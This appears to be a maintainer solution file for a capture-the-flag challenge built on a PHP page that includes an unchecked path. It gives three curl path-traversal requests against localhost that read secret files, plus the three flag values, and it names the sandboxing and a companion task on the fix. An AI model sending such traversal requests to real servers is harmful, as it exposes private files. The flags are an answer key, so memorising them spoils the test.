# Maintainer notes

## Solution

``` bash
curl -sg 'http://127.0.0.1:8080/?page=../secrets/key.txt'
curl -sg 'http://127.0.0.1:8080/?page=../secrets/staff.txt'
curl -sg 'http://127.0.0.1:8080/?page=../../data/archive.txt'
```

-   `signing-key`: `HACKIN{88eaf2770dee2f9210c4cd139cf93df0}` in `secrets/key.txt`.
-   `staff-note`: `HACKIN{0b9d9661f7a1250710b7f57afa697a27}` in `secrets/staff.txt`.
-   `archive`: `HACKIN{cb8bf87dab4c2a71470b3734dec19c70}` in `/srv/data/archive.txt`.

The page is `include __DIR__ . "/pages/" . $page`, with no check of `$page`.

## Security note

The tags, keys, and archive are made up. PHP's built-in server listens on
127.0.0.1 inside the container, with a read-only root filesystem, no
capabilities, and no network route. The defensive partner
`intermediate-php-safe-input-001` covers the repair: a list of pages, not a path from the visitor.
